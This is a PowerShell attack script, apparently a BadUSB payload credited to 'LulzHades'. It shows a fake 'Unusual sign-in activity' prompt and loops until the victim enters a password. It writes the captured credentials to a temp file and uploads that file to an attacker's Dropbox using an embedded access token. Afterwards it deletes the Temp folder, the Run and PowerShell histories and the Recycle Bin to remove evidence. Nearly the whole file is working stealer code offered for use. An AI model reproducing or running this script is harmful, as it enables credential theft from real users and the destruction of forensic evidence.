############################################################################################################################################################                      
#
# _______                       __  __  __                 ______                       __        __ 
#|       \                     |  \|  \|  \               /      \                     |  \      |  \
#| $$$$$$$\  ______  __     __  \$$| $$| $$_______       |  $$$$$$\ __    __   ______   \$$  ____| $$
#| $$  | $$ /      \|  \   /  \|  \| $$ \$/       \      | $$   \$$|  \  |  \ /      \ |  \ /      $$
#| $$  | $$|  $$$$$$\\$$\ /  $$| $$| $$  |  $$$$$$$      | $$      | $$  | $$|  $$$$$$\| $$|  $$$$$$$
#| $$  | $$| $$    $$ \$$\  $$ | $$| $$   \$$    \       | $$   __ | $$  | $$| $$  | $$| $$| $$  | $$
#| $$__/ $$| $$$$$$$$  \$$ $$  | $$| $$   _\$$$$$$\      | $$__/  \| $$__/ $$| $$__/ $$| $$| $$__| $$
#| $$    $$ \$$     \   \$$$   | $$| $$  |       $$       \$$    $$ \$$    $$| $$    $$| $$ \$$    $$
# \$$$$$$$   \$$$$$$$    \$     \$$ \$$   \$$$$$$$         \$$$$$$   \$$$$$$ | $$$$$$$  \$$  \$$$$$$$
#                                                                            | $$                    
#                                                                            | $$                    
#                                                                             \$$                    
#                                                                                           By LulzHades
############################################################################################################################################################

#Version 1.0
#Last updated 24/02/2023
#Fixed for Windows 11 – credential prompt now works reliably on both fresh and warm systems
#Credits: bad-antics (GitHub) for the fix logic and improvements

#------------------------------------------------------------------------------------------------------------------------------------

$DropBoxAccessToken = "<sl.u.AG50vSMJyHox0U_oCJJKO090hfGNMtoHDNEr09q-zMIIiD9Drk1_soIG_SsVwZ8RKDKWMdGibq82WIGrSYJffsVGSPAzAU3LfHv_ZdfmYsyLwNMuPjF2w5NIpAF-3lbonORdHkBQQLdcxxKhGb8wvyp7ARYIzpmYWc1fMFgnxFMhBDYEHQp89dlS-HcVwtc078DUCFRWpQ_hOyBES7yZmEigk0HPrxYLit_rhAVVfQjNzvE_ZGhnKVxmCZsKPVOBi8Y5DhWu_dLKe9vs19z0_NKEDuDQKEDpxKm5ak3Mbj0s-cSBkofZrmb2mizP1Kyd5vzN6fwuRibCEhHZRVA8Kp3K3qQcs3zkZbsSmH-37r55MstoHZ1I6UmZkrp08ZYXlqFjR_YYVnG4HQmOk-suSzJSbL9doRfytutGJUej2hDLNcnjuYwJKZyKKUKr8mecOYNY9So2llBLcAxxVxPo-eSCIjKMXy0LLr6Z25nJ2AX3cEeIIjlZLMXRz9Y-UwTTG7LqC_3M0KakIV9fNj3R0RUCfqvsJdS7KEb2uEIipQehSWU5UJMhUwRykm4SxE75JPt0q1grixKdL3S_z3V_uGHb55vfImRVfOvbVOQsANBMIA5-N-2-WlJniTNls2zfnBKiHciIF1oCpyaFRhdXIZ-UBCoQUK0xrn8bmB6Dq-VkbTMJMBXMxJpa-KE5uNxv-zLLVsr-lb0LEulJQKf5zKrsOIg-lnER5XcXHMW6-Uc6qXjMfswZo537u77RuQdErAAK5EDnH6Ft-5UIBnTO9i8LuiGIJN7ETt5owzUHgRrf3gDP96dFYlVTEcQXf2kf67-NM7xyyQVLfvqkCp1HT8s91Ysc4fWH5uj9FWNBKlZ4M_CjrwbBbUIj-gHKAPyVfeTalpI5xXAXbAPnxD7886jZbf38gkExBqNw4FOEtQH_XZWqDi-MVA14kq3fYe-Fc4mINU8ZiAXEpQtpT27mdeKujEp7XhvsccyNGNFgw1t3ntMiz4YqDISQb4RafdvEGyLbwYkVcu1BC_d8_4_FsEZ7NIl6SLYzb4P2b1INIyLxCHIs_a-fnCsWNQlXHz8aJrr4mq-qiIeDeMleclKnKc0qNbSL8Zq8hABHpR8XOpZRPf5xM0vqjCDzeW5KP0SBn-o4XkfPx7iEjFRZudYBN9PPuWSXdhFvIpxcZC6ZRxenY9TmvzMVHjPB8o4oz-f6_XaGeqYuavHuPB5WY4RqH_gi98jAlGUp8ie0CGbNZBpCS8c9Jil-jRqM9y_3QHmZcIm3dkd-22TmPeJwW0sUzFAX0fK6Al3uoneHTZWXxGxywHIzzqfDikfoFcITz-YXEFA>"
$FileName = "$env:USERNAME-$(get-date -f yyyy-MM-dd_hh-mm)_User-Creds.txt"

#------------------------------------------------------------------------------------------------------------------------------------

<# 
   This function has been rewritten for Windows 11 compatibility based on the analysis by bad-antics.
   Key improvements from bad-antics:
   - Start-Sleep to give credential provider time to initialize (fixes "warm system" issues)
   - try/catch around Get-Credential to prevent null reference errors
   - [string]::IsNullOrEmpty() check instead of .NET method calls on potentially null objects
   - Proper handling of Cancel button (continue loop)
   - Uses Get-Credential which is reliable on Windows 11 22H2+
#>

function Get-Creds {
    Add-Type -AssemblyName System.Windows.Forms   # For message box

    # bad-antics: small delay allows credential provider to initialize (critical on warm systems)
    Start-Sleep -Seconds 2

    do {
        try {
            $cred = Get-Credential -Message "Unusual sign-in activity detected. Verify your identity." -UserName ([Environment]::UserDomainName + '\' + [Environment]::UserName)
        } catch {
            # If an error occurs (e.g., dialog fails), retry – bad-antics recommendation
            continue
        }
        if ($cred -eq $null) {
            # User clicked Cancel – loop again (bad-antics: prevents crash)
            continue
        }
        $networkCred = $cred.GetNetworkCredential()
        $pass = $networkCred.Password
        # bad-antics: use [string]::IsNullOrEmpty for safe null/empty check
        if ([string]::IsNullOrEmpty($pass)) {
            [System.Windows.Forms.MessageBox]::Show("Password cannot be empty! Please try again.", "Error",
                [System.Windows.Forms.MessageBoxButtons]::OK, [System.Windows.Forms.MessageBoxIcon]::Error)
        }
    } while ([string]::IsNullOrEmpty($pass))

    # Return the credentials as a formatted list (same as original output)
    return $networkCred | fl
}

#----------------------------------------------------------------------------------------------------

<# This is to pause the script until a mouse movement is detected #>

function Pause-Script{
Add-Type -AssemblyName System.Windows.Forms
$originalPOS = [System.Windows.Forms.Cursor]::Position.X
$o=New-Object -ComObject WScript.Shell

    while (1) {
        $pauseTime = 3
        if ([Windows.Forms.Cursor]::Position.X -ne $originalPOS){
            break
        }
        else {
            $o.SendKeys("{CAPSLOCK}");Start-Sleep -Seconds $pauseTime
        }
    }
}

#----------------------------------------------------------------------------------------------------

# This script repeatedly presses the capslock button; this snippet will make sure capslock is turned back off 

function Caps-Off {
Add-Type -AssemblyName System.Windows.Forms
$caps = [System.Windows.Forms.Control]::IsKeyLocked('CapsLock')

#If true, toggle CapsLock key, to ensure that the script doesn't fail
if ($caps -eq $true){

$key = New-Object -ComObject WScript.Shell
$key.SendKeys('{CapsLock}')
}
}
#----------------------------------------------------------------------------------------------------

<# This is to call the function to pause the script until a mouse movement is detected then activate the pop-up #>

Pause-Script

Caps-Off

Add-Type -AssemblyName System.Windows.Forms

[System.Windows.Forms.MessageBox]::Show("Please re-authenticate your account!","Account Warning",[System.Windows.Forms.MessageBoxButtons]::OK,[System.Windows.Forms.MessageBoxIcon]::Warning)

$creds = Get-Creds

#------------------------------------------------------------------------------------------------------------------------------------

<# This is to save the gathered credentials to a file in the temp directory #>

echo $creds >> $env:TMP\$FileName

#------------------------------------------------------------------------------------------------------------------------------------

<# This is to upload your files to DropBox #>

$TargetFilePath="/$FileName"
$SourceFilePath="$env:TMP\$FileName"
$arg = '{ "path": "' + $TargetFilePath + '", "mode": "add", "autorename": true, "mute": false }'
$authorization = "Bearer " + $DropBoxAccessToken
$headers = New-Object "System.Collections.Generic.Dictionary[[String],[String]]"
$headers.Add("Authorization", $authorization)
$headers.Add("Dropbox-API-Arg", $arg)
$headers.Add("Content-Type", 'application/octet-stream')
Invoke-RestMethod -Uri https://content.dropboxapi.com/2/files/upload -Method Post -InFile $SourceFilePath -Headers $headers

#------------------------------------------------------------------------------------------------------------------------------------

<# This is to clean up behind you and remove any evidence to prove you were in the system #>

# Delete contents of Temp folder 
rm $env:TEMP\* -r -Force -ErrorAction SilentlyContinue

# Delete run box history
reg delete HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\Explorer\RunMRU /va /f

# Delete powershell history
Remove-Item (Get-PSreadlineOption).HistorySavePath

# Deletes contents of recycle bin
Clear-RecycleBin -Force -ErrorAction SilentlyContinue
